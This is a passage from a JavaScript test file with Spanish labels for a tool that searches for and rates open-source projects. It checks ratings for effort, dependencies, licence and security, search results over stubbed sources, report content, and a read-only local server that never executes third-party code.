t(vp.valoracion.relevancia.nivel === 'no_se_sabe' && vp.valoracion.madurez.nivel === 'no_se_sabe' && vp.valoracion.seguridad.nivel === 'no_se_sabe' && vp.valoracion.esfuerzo.nivel === 'no_se_sabe' && vp.valoracion.dependencias.nivel === 'no_se_sabe', 'sin datos: «no se sabe», no un 5 de relleno')
t(vp.valoracion.documentacion.nivel === 'desfavorable' && vp.valoracion.licencia.nivel === 'desfavorable', 'sin README ni licencia: se dice')
t(vp.procedencia.desconocido.some((d) => /Dependencias/.test(d.dato)) && vp.procedencia.desconocido.some((d) => /Actividad/.test(d.dato)) && vp.procedencia.desconocido.some((d) => /Colaboradores/.test(d.dato)), 'lo que falta va a «desconocido» con su motivo')

// Esfuerzo de integración: reglas legibles.
const esf = (x, e, pa, paquete) => esfuerzoDeIntegracion({ x, e, pa, paquete }).nivel
t(esf({}, { clase: 'lista' }, null, null) === 'no_aplica', 'una lista: no aplica')
t(esf({ lenguaje: 'Python' }, { clase: 'aplicacion' }, null, null) === 'muy_alto', 'en Python: muy alto (servicio aparte o referencia)')
t(esf({ lenguaje: 'TypeScript' }, { clase: 'aplicacion' }, null, analizarPaquete(null)) === 'no_se_sabe', 'JS sin package.json: no se sabe')
const libPeq = analizarPaquete(pkg({ dependencies: { nanoid: '^5.0.0' }, peerDependencies: { react: '^18.0.0' } }), { josstyle: JOSSTYLE })
t(esf({ lenguaje: 'TypeScript' }, { clase: 'biblioteca' }, libPeq) === 'bajo', 'biblioteca pequeña con la misma tecnología: bajo')
t(esf({ lenguaje: 'TypeScript' }, { clase: 'aplicacion' }, appReact) === 'medio', 'una aplicación entera, aunque encaje: medio (hay que extraer la parte útil)')
t(esf({ lenguaje: 'TypeScript' }, { clase: 'aplicacion' }, next) === 'alto', 'Next.js con OpenAI: alto')
t(esf({ lenguaje: 'TypeScript' }, { clase: 'aplicacion' }, servidor) === 'muy_alto' && esf({ lenguaje: 'JavaScript' }, { clase: 'aplicacion' }, electron) === 'muy_alto', 'servidor propio o Electron: muy alto')
t(/docs\/28/.test(esfuerzoDeIntegracion({ x: { lenguaje: 'TypeScript' }, e: { clase: 'aplicacion' }, pa: appReact }).texto), 'el esfuerzo es orientativo y lo fija docs/28')
const vNext = valorarProyecto({ x: xBase, e: eBase, paquete: next, para: 'x', hoy: HOY })
t(vNext.valoracion.dependencias.nivel === 'desfavorable' && /OpenAI/.test(vNext.valoracion.dependencias.texto) && /orientativo/.test(vNext.valoracion.dependencias.texto), 'IA generativa de pago: dependencias desfavorables, con coste orientativo')
const vPeligro = valorarProyecto({ x: { ...xBase, eco: null }, e: eBase, paquete: peligro, para: 'x', hoy: HOY })
t(vPeligro.valoracion.seguridad.nivel === 'desfavorable' && /scripts al instalar/.test(vPeligro.valoracion.seguridad.texto), 'scripts al instalar y sospechosos: seguridad desfavorable')

// ═════════════ OBJETIVO 4 — Motor, informes y servidor ═════════════
const REPO = { full_name: 'org/recetas', description: 'Self-hosted recipe manager with meal planner and shopping list', topics: ['recipes', 'meal-planner', 'shopping-list', 'self-hosted'], license: { spdx_id: 'AGPL-3.0' }, language: 'TypeScript', html_url: 'https://github.com/org/recetas', stargazers_count: 900, forks_count: 50, pushed_at: '2026-12-01T00:00:00Z', created_at: '2022-01-01T00:00:00Z', archived: false, fork: false, homepage: '' }
const README_REC = '# Recetas\nA self-hosted recipe manager. Import recipes, meal planning and a shared shopping list.\n\n## Installation\ndocker compose up\n\n## Usage\n' + 'Text. '.repeat(500)
const FALSAS = {
  ...proyectosReales, FUENTES_CATALOGO,
  buscarRepositoriosGitHub: async () => [repoGitHubACandidato(REPO)],
  buscarGitLab: async () => [], buscarHuggingFace: async () => [],
  leerReadmeProyecto: async () => ({ texto: README_REC, url: 'https://github.com/org/recetas/blob/HEAD/README.md' }),
  fichaEcosystems: async () => ({ committers: 25, scorecard: 6.5, seguridad: true, contribuir: true, etiquetas: 80, fuente: 'ecosyste.ms (CC-BY-SA-4.0)' }),
  proyectoPorId: async (ref) => (ref.ruta === 'org/recetas' ? repoGitHubACandidato(REPO) : ref.ruta === 'org/otra' ? repoGitHubACandidato({ ...REPO, full_name: 'org/otra', html_url: 'https://github.com/org/otra', language: 'Python' }) : null),
  analizarPaqueteProyecto: async (c) => (c.lenguaje === 'Python' ? { estado: 'no_aplica', aplicable: false, texto: ESTADOS_PAQUETE.no_aplica } : { ...appReact, url: `https://github.com/${c.nombre}/blob/HEAD/package.json` }),
  leerPaqueteJosStyle: async () => JOSSTYLE,
  buscarSkills: async () => [], buscarMcp: async () => [], catalogoPlugins: async () => [], buscarNpm: async () => [], buscarGitHub: async () => [], enriquecer: async (c) => c,
}
const rRec = await buscarUniversal({ necesidad: 'una app de recetas con lista de la compra y planificador de comidas', tipos: ['proyecto'], fuentes: FALSAS, hoy: HOY })
t(validarResultado(rRec).length === 0, `el resultado sigue cumpliendo el contrato josstyle.buscador/1: ${validarResultado(rRec).join('; ')}`)
t(rRec.resultados[0]?.ajuste.veredicto === 'resuelve' && rRec.resultados[0].ajuste.capacidades.length === 3, 'una búsqueda que antes iba en provisional ahora resuelve con tres capacidades probadas')
t(rRec.entendida.proyecto.relacionadas.length > 0 && rRec.entendida.proyecto.categorias[0].id === 'cocina' && rRec.entendida.proyecto.confianza === 'catalogo', 'el resultado dice capacidades, relacionadas, categoría y confianza')
const rPl = await buscarUniversal({ necesidad: 'una app para cuidar mis plantas y recordar el riego', tipos: ['proyecto'], fuentes: FALSAS, hoy: HOY })
t(rPl.avisos.some((a) => /PROVISIONAL/.test(a) && /plants watering/.test(a) && /nunca pasa de «parcial»/.test(a)), 'la búsqueda provisional se avisa con sus consultas en inglés')
t(rPl.resultados.every((x) => x.ajuste.veredicto !== 'resuelve' && x.ajuste.confianza === 'baja'), 'en provisional ningún resultado sale como «resuelve»')
const f = await verProyecto({ id: 'github:org/recetas', para: 'una app de recetas', fuentes: FALSAS, hoy: HOY })
t(f.paquete?.estado === 'analizado' && f.valoracion && f.procedencia && f.entendida?.capacidades[0].id === 'recetas', 'la ficha trae package.json, valoración, procedencia y lo entendido')
t(f.valoracion.licencia.nivel === 'desfavorable' || f.valoracion.licencia.nivel === 'con_reservas', 'AGPL para adaptar dentro de JosStyle: la licencia no sale favorable')
const fSin = await verProyecto({ id: 'github:org/recetas', fuentes: FALSAS, hoy: HOY, conPaquete: false })
t(fSin.paquete === null && fSin.valoracion.esfuerzo.nivel !== undefined, 'se puede pedir la ficha sin el análisis de package.json')
const md = informeProyecto(f)
t(['## Valoración razonada', '## Análisis técnico (package.json)', '## De dónde sale cada dato', '**Comprobado**', '**Declarado**', '**Inferido**', '**Desconocido'].every((s) => md.includes(s)), 'el informe Markdown enseña valoración, análisis técnico y procedencia')
t(md.includes('no se ejecuta') && md.includes('no es integración real'), 'el informe repite que nada se ejecuta y que compatibilidad no es integración')
const comp = await compararProyectos({ ids: ['github:org/recetas', 'github:org/otra'], para: 'una app de recetas', fuentes: FALSAS, hoy: HOY })
const mdc = informeComparacion(comp)
t(mdc.includes('Tecnología (package.json)') && mdc.includes('Esfuerzo') && mdc.includes('Muy alto'), 'la comparación añade tecnología del package.json y esfuerzo (Python: muy alto)')
t(comp.fichas.some((x) => x.paquete?.estado === 'no_aplica'), 'en la comparación, un proyecto sin package.json dice «no aplica» en vez de inventar')

// Servidor visual: catálogo de capacidades (solo lectura).
const srv = crearServidor({ fuentes: FALSAS, leerRegistro: async () => ({ version: 1, soluciones: {}, investigaciones: [] }), hoy: () => HOY })
await new Promise((r) => srv.listen(0, '127.0.0.1', r))
const base = `http://127.0.0.1:${srv.address().port}`
const caps = await (await fetch(`${base}/api/capacidades`)).json()
t(caps.total === CAPACIDADES.length && caps.categorias.length >= 12 && Array.isArray(caps.pendientes), '/api/capacidades devuelve el catálogo y las pendientes')
const fp = await (await fetch(`${base}/api/proyecto?id=github:org/recetas&para=${encodeURIComponent('una app de recetas')}`)).json()
t(fp.valoracion && fp.paquete && fp.procedencia, '/api/proyecto devuelve la ficha ampliada')
t((await fetch(`${base}/api/capacidades`, { method: 'POST' })).status === 405, 'el servidor sigue siendo de solo lectura')
srv.close()
const app = readFileSync(join(AQUI, 'ui', 'app.js'), 'utf8')
t(/seccionValoracion/.test(app) && /seccionPaquete/.test(app) && /seccionProcedencia/.test(app) && /provisional/.test(app), 'la interfaz pinta valoración, package.json, procedencia y el aviso de provisional')
t(!/innerHTML|insertAdjacentHTML|outerHTML/.test(app), 'la interfaz sigue sin innerHTML: todo con textContent')
const fuentesTxt = ['analisisPaquete.mjs', 'fichaProyecto.mjs', 'catalogoCapacidades.mjs', 'proyectos.mjs'].map((a) => readFileSync(join(AQUI, a), 'utf8')).join('\n')
t(!/child_process|spawn\(|exec\(|npm (i|install|ci)\b[^-]|eval\(|new Function/.test(fuentesTxt.replace(/\/\/.*$/gm, '').replace(/'[^'\n]*'|`[^`\n]*`/g, "''")), 'nada instala, ejecuta ni evalúa código de terceros')

console.log(mal ? `✖ Capacidades y análisis técnico: ${ok} correctas, ${mal} fallos` : `✔ Capacidades y análisis técnico: ${ok} correctas, 0 fallos`)
process.exit(mal ? 1 : 0)
